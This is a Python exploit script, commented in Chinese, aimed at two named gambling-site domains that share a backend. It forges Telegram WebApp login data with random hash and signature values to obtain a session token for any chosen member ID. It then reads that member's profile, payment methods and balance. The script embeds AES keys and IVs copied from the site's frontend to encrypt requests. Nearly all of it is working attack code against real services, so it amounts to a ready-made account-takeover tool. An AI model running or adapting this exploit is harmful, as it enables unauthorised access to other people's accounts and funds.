#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Telegram WebApp 一键登录未验签 -> 任意会员会话
目标: https://www.gd2bet1-vip1321.com  /  H5: https://www.n9b1b1e0b8.cc （同后端）
接口: POST /site/api/v1/user/loginRegisterByTg   (needToken:false)
用法: python tg_initdata_unsigned_login.py <任意数字tg_id>
依赖: pip install requests pycryptodome
说明: AES 常量来自前端公开 bundle（index-*.js / h5_main.js），非账号凭据。
"""
import base64, json, os, random, string, sys, time
import requests
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad

BASE = "https://www.gd2bet1-vip1321.com"   # 或 https://www.n9b1b1e0b8.cc
EN = "n3JLlnLZRYRhYSfI1GLLbhmLsG1NpxcC"   # url/body key
TN = "NwW22h5SeYbIqzLO"                   # url/body iv
NN = "HSWs1Sn37KRTYzexx6mU8gKxwntequrR"   # X-API-HACK-XXXXX key
RN = "P0LVP2bqTpmhecOt"                   # X-API-HACK-XXXXX iv
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36"


def aes_b64(plain: bytes, key=EN, iv=TN) -> str:
    c = AES.new(key.encode(), AES.MODE_CBC, iv.encode())
    return base64.b64encode(c.encrypt(pad(plain, 16))).decode()


def aes_dec_b64(blob: str, key=EN, iv=TN) -> str:
    c = AES.new(key.encode(), AES.MODE_CBC, iv.encode())
    return unpad(c.decrypt(base64.b64decode(blob)), 16).decode()


def rnd(n=32):
    return "".join(random.choice(string.ascii_letters + string.digits) for _ in range(n))


class Main:
    def __init__(self, base=BASE, token=""):
        self.base = base.rstrip("/")
        self.token = token
        self.s = requests.Session()
        self.s.headers.update({
            "User-Agent": UA,
            "Accept": "application/json, text/plain, */*",
            "Origin": self.base,
            "Referer": self.base + "/",
        })

    def headers(self):
        return {
            "X-API-HACK-XXXXX": aes_b64(json.dumps({"tt": int(time.time() * 1000), "xx": ""}, separators=(",", ":")).encode(), NN, RN),
            "X-API-VERSION": "v1.0.0",
            "X-API-UUID": rnd(32),
            "X-API-CLIENT": "web",
            "X-API-TOKEN": self.token,
            "X-Request-Id": rnd(32),
            "X-API-SITE": "1000",
            "Content-Type": "application/json;charset=UTF-8",
        }

    def post(self, path, data=None):
        ts = str(int(time.time()))
        enc_path = "/xxxx/" + aes_b64((ts + path).encode())
        body = aes_b64(json.dumps(data or {}, separators=(",", ":")).encode())
        r = self.s.post(self.base + enc_path, data=body, headers=self.headers(), timeout=30)
        out = {"http": r.status_code, "raw": r.text[:300], "path": path}
        try:
            out["json"] = json.loads(aes_dec_b64(r.text))
        except Exception as e:
            out["decrypt_error"] = repr(e)
        return out


def main():
    tg_id = sys.argv[1] if len(sys.argv) > 1 else "100000001"
    base = sys.argv[2] if len(sys.argv) > 2 else BASE
    m = Main(base)

    # 0) 可选：匿名取 bot 配置（仅便于构造 OIDC 分支，本分支不需要）
    print("[0] /bbs/api/v1/telegram/bot ->", json.dumps(m.post("/bbs/api/v1/telegram/bot", {}).get("json"), ensure_ascii=False)[:300])

    # 1) 伪造 Telegram initData：hash/signature 全随机，auth_date 当前秒
    payload = {
        "id": tg_id,
        "username": "tgfakeuser",
        "auth_date": int(time.time()),
        "hash": os.urandom(32).hex(),        # 任意 64 hex，不参与验签
        "signature": os.urandom(16).hex(),   # 任意 20~256 字符
        "first_name": "Tg",
        "language_code": "en",
        "iCode": "",
        "rCode": "",
        "version": "1.0",
    }
    r1 = m.post("/site/api/v1/user/loginRegisterByTg", payload)
    print("[1] login ->", json.dumps(r1.get("json", r1), ensure_ascii=False)[:500])
    data = (r1.get("json") or {}).get("data") or {}
    token = data.get("token") or ""
    if not token:
        print("[!] 无 token：检查 6008 回显（格式/时间窗）或 AES 常量")
        return

    # 2) 会话自证
    m.token = token
    print("[2] member/info ->", json.dumps(m.post("/site/api/v1/user/member/info", {"isPop": "1"}).get("json"), ensure_ascii=False)[:400])

    # 3) 资金面：无 token -> 6001；带 token -> 6000
    print("[3] payment/types ->", json.dumps(m.post("/fd/api/v1/payment/types", {}).get("json"), ensure_ascii=False)[:400])
    print("[4] transfer/getBalance ->", json.dumps(m.post("/fd/api/v1/transfer/getBalance", {"withLockMoney": 1}).get("json"), ensure_ascii=False)[:300])
    print("[*] control (no token):", json.dumps(Main(base).post("/fd/api/v1/payment/types", {}).get("json"), ensure_ascii=False)[:200])


if __name__ == "__main__":
    main()
